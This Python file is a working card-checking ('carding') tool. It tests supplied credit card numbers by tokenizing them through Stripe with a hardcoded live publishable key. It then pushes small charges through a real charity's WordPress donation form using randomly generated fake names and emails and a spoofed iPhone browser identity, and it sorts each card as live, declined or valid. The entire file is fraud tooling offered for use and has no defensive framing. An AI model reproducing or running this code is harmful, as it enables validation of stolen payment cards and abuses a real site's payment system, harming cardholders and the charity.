import random
import string
import time
from typing import Any

from ubb.func import http

UA = (
    "Mozilla/5.0 (iPhone; CPU iPhone OS 15_5 like Mac OS X) "
    "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.4 Mobile/15E148 Safari/604.1"
)

GATEWAY = {
    "publishable_key": "pk_live_RhohJY61ihLIp0HRdJaZj8vj",
    "charge_url": "https://www.breslov.info/wp-admin/admin-ajax.php",
}


def _identity() -> dict[str, str]:
    letters = string.ascii_lowercase
    first = "".join(random.choice(letters) for _ in range(6))
    last = "".join(random.choice(letters) for _ in range(6))
    return {"name": f"{first}+{last}", "email": f"{first}.{last}@gmail.com"}


def _classify(text: str) -> str:
    lowered = text.lower()
    if "security code is" in lowered or "security code" in lowered:
        return "ccn"
    if "true" in lowered or "payment successful" in lowered:
        return "live"
    if "declined" in lowered:
        return "declined"
    if "purchase" in lowered or "funds" in lowered:
        return "valid"
    return "declined"


async def check_card(number: str, month: str, year: str, cvc: str, amount: int = 1) -> dict[str, Any]:
    started = time.perf_counter()
    identity = _identity()

    fingerprint = await http.post(
        "https://m.stripe.com/6",
        pdata={},
        headers={
            "user-agent": UA,
            "accept": "application/json, text/plain, */*",
            "content-type": "application/x-www-form-urlencoded",
        },
    )
    body = fingerprint.json()
    guid, muid, sid = body["guid"], body["muid"], body["sid"]

    token_payload = {
        "guid": guid,
        "muid": muid,
        "sid": sid,
        "key": GATEWAY["publishable_key"],
        "card[name]": identity["name"],
        "card[number]": number,
        "card[exp_month]": month,
        "card[exp_year]": year,
        "card[cvc]": cvc,
    }
    token_res = await http.post(
        "https://api.stripe.com/v1/tokens",
        pdata=token_payload,
        headers={
            "user-agent": UA,
            "content-type": "application/x-www-form-urlencoded",
            "accept": "application/json",
            "origin": "https://js.stripe.com",
            "referer": "https://js.stripe.com/",
        },
    )
    token_body = token_res.json()
    token_id = token_body["id"]
    card = token_body.get("card", {})

    charge_payload = {
        "action": "wp_full_stripe_payment_charge",
        "formName": "Donate",
        "fullstripe_name": identity["name"],
        "fullstripe_email": identity["email"],
        "fullstripe_custom_amount": amount,
        "stripeToken": token_id,
    }
    charge_res = await http.post(
        GATEWAY["charge_url"],
        pdata=charge_payload,
        headers={
            "user-agent": UA,
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "accept": "application/json, text/javascript, */*; q=0.01",
        },
        cookies={"stripe_mid": muid, "stripe_sid": sid},
    )
    message = charge_res.json().get("msg", charge_res.text)

    return {
        "outcome": _classify(charge_res.text),
        "message": message,
        "brand": card.get("brand"),
        "country": card.get("country"),
        "elapsed": round(time.perf_counter() - started, 2),
    }